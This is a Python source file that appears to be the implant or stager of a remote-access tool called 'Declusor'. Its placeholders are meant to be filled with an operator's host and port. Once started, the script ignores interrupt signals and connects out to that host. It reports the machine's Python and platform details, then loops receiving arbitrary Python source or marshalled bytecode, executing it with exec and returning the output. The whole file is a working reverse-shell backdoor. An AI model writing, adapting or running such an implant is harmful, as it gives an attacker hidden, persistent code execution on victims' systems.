import importlib.util
import io
import json
import marshal
import platform
import signal
import struct
import sys

from types import CodeType
from typing import Any, Dict, Optional, Tuple

HOST, PORT, ACK = ("$DECLUSOR_HOST", int("$DECLUSOR_PORT"), bytes.fromhex("$DECLUSOR_ACK"))
CH_EXIT = int("$DECLUSOR_CH_EXIT")
CH_STDOUT = int("$DECLUSOR_CH_STDOUT")
CH_HEARTBEAT = int("$DECLUSOR_CH_HEARTBEAT")
MAX_TLV_FRAME_SIZE = int("$DECLUSOR_MAX_TLV_FRAME_SIZE")
SESSION_SCOPE: Dict[str, Any] = {"__name__": "__declusor__"}

"$DECLUSOR_TRANSPORT_CONNECTOR"


def _read_frame(chan: Any) -> Optional[Tuple[int, bytes]]:
    header = chan.read_exact(5)

    if header is None:
        return None

    channel, length = struct.unpack(">BI", header)

    if length > MAX_TLV_FRAME_SIZE:
        raise ValueError(f"TLV frame payload exceeds maximum size of {MAX_TLV_FRAME_SIZE} bytes.")

    data = chan.read_exact(length)

    if data is None:
        return None

    return channel, data


def _send_frame(chan: Any, channel: int, data: bytes) -> None:
    if len(data) > MAX_TLV_FRAME_SIZE:
        raise ValueError(f"TLV frame payload exceeds maximum size of {MAX_TLV_FRAME_SIZE} bytes.")

    chan.write(struct.pack(">BI", channel, len(data)) + data)


def _compile_or_unmarshal(payload_bytes: bytes, filename: str) -> CodeType:
    try:
        obj = marshal.loads(payload_bytes)

        if isinstance(obj, CodeType):
            return obj
    except Exception:
        pass

    source = payload_bytes.decode(errors="replace")
    return compile(source, filename, "exec")


def _execute(payload_bytes: bytes, chan: Any) -> None:
    buf = io.StringIO()
    old_out, old_err = sys.stdout, sys.stderr

    try:
        sys.stdout = sys.stderr = buf
        code = _compile_or_unmarshal(payload_bytes, "<remote>")
        exec(code, SESSION_SCOPE)
    except BaseException as exc:
        buf.write(f"[py_socket error] {type(exc).__name__}: {exc}\n")
    finally:
        sys.stdout, sys.stderr = old_out, old_err

    output = buf.getvalue().encode(errors="replace")

    if output:
        _send_frame(chan, CH_STDOUT, output)

    _send_frame(chan, CH_EXIT, b"")


def main() -> None:
    try:
        signal.signal(signal.SIGINT, signal.SIG_IGN)
    except (AttributeError, ValueError):
        pass

    existing_chan = globals().get("_chan")
    if existing_chan is not None:
        chan = existing_chan
    else:
        chan = _connect(globals().get("_sock"))

    try:
        SESSION_SCOPE["_send_frame"] = lambda ch, data: _send_frame(chan, ch, data)

        metadata = json.dumps(
            {
                "version": list(sys.version_info[:3]),
                "magic": importlib.util.MAGIC_NUMBER.hex(),
                "platform": sys.platform,
                "implementation": platform.python_implementation(),
            }
        ).encode("utf-8")

        _send_frame(chan, CH_STDOUT, metadata)

        libraries_frame = _read_frame(chan)

        if libraries_frame is not None:
            _, libraries_bytes = libraries_frame

            try:
                libraries_code = _compile_or_unmarshal(libraries_bytes, "<libraries>")
                exec(libraries_code, SESSION_SCOPE)
            except (Exception, SystemExit) as exc:
                err_msg = f"[py_socket library error] {type(exc).__name__}: {exc}\n"
                sys.stderr.write(err_msg)

        chan.write(ACK)

        while True:
            frame = _read_frame(chan)
            if frame is None:
                break

            channel, payload_bytes = frame

            if channel == CH_HEARTBEAT:
                _send_frame(chan, CH_HEARTBEAT, b"")
                continue

            _execute(payload_bytes, chan)
    finally:
        chan.close()


if __name__ == "__main__" or "_chan" in globals() or "_sock" in globals():
    main()
